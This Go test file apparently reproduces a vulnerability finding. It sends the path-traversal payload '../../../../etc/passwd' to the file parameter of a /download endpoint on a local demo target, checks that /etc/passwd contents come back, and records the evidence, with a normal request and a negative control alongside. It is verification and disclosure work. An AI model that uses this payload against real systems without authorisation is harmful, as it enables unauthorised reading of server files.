// Reproduction for fnd_269dca93 - path traversal / arbitrary file read via the
// `file` parameter of GET /download (CWE-22).
//
// Claim under test: `../` sequences in `file` are not neutralised, so any file
// readable by the service user can be fetched - demonstrated with /etc/passwd.
// The normal `welcome.txt` download is captured for contrast, and a
// non-existent name is used as a negative control (proves the handler really
// resolves files on disk instead of always returning a canned body).
//
// Non-destructive: read-only GETs of two world-readable files.
//
// Run:
//
//	REPRO_TARGET_URL=http://127.0.0.1:18080 go test -v -count=1 ./findings/fnd_269dca93/...
package pathtraversal

import (
	"strings"
	"testing"

	"exocomp-repro/internal/repro"
)

func TestPathTraversalViaDownloadFile(t *testing.T) {
	base := repro.TargetURL(t)
	repro.RequireReachable(t, base)

	// 1. Normal, intended behaviour.
	normal := repro.Get(t, base+"/download?file=welcome.txt")
	repro.Log(t, "normal GET /download?file=welcome.txt", normal)

	// 2. Traversal payload - exact payload from the finding evidence.
	//    `../` is left unescaped on purpose so the request line matches the PoC.
	traversal := repro.Get(t, base+"/download?file=../../../../etc/passwd")
	repro.Log(t, "traversal GET /download?file=../../../../etc/passwd", traversal)

	// 3. Negative control: a name that does not exist must fail.
	missing := repro.Get(t, base+"/download?file=exocomp-does-not-exist.txt")
	repro.Log(t, "control GET /download?file=exocomp-does-not-exist.txt", missing)

	// --- Evidence artefact -------------------------------------------------
	var ev strings.Builder
	ev.WriteString("fnd_269dca93 - path traversal / arbitrary file read via /download?file=\n")
	ev.WriteString("target: " + base + "\n")
	ev.WriteString("note: read-only GETs of welcome.txt, ../../../../etc/passwd and a non-existent name.\n\n")
	ev.WriteString("=== 1) intended download (contrast) ===\n" + normal.Dump() + "\n")
	ev.WriteString("=== 2) traversal payload ===\n" + traversal.Dump() + "\n")
	ev.WriteString("=== 3) negative control (name does not exist) ===\n" + missing.Dump() + "\n")
	repro.SaveEvidence(t, "fnd_269dca93_download_path_traversal.txt", ev.String())

	// --- Assertions --------------------------------------------------------
	if normal.StatusCode != 200 || !strings.Contains(normal.Body, "Welcome to the exocomp-demos") {
		t.Errorf("intended download broken: status=%s body=%q", normal.Status, trunc(normal.Body, 120))
	}

	if traversal.StatusCode != 200 {
		t.Fatalf("traversal request returned %s, expected 200 with file contents", traversal.Status)
	}
	if got := traversal.Header.Get("Content-Type"); got != "application/octet-stream" {
		t.Errorf("traversal Content-Type = %q, expected application/octet-stream", got)
	}
	if traversal.Body == normal.Body {
		t.Errorf("traversal body equals the welcome.txt body - no traversal occurred")
	}
	for _, want := range []string{"root:x:0:0:", "www-data:x:33:33:", "nobody:x:65534:65534:"} {
		if !strings.Contains(traversal.Body, want) {
			t.Errorf("traversal body does not contain %q - /etc/passwd not disclosed", want)
		}
	}
	if len(traversal.Body) < 200 {
		t.Errorf("traversal body suspiciously short (%d bytes) for /etc/passwd", len(traversal.Body))
	}

	// Negative control: the endpoint must not serve a fake body for a missing
	// file, otherwise the positive result would be meaningless.
	if missing.StatusCode == 200 {
		t.Errorf("negative control returned 200 for a non-existent file: %q", trunc(missing.Body, 120))
	}

	if t.Failed() {
		t.Fatalf("fnd_269dca93 NOT reproduced")
	}
	t.Logf("fnd_269dca93 REPRODUCED: /download?file=../../../../etc/passwd returned %d bytes of the server's /etc/passwd",
		len(traversal.Body))
}

func trunc(s string, n int) string {
	if len(s) > n {
		return s[:n] + "..."
	}
	return s
}

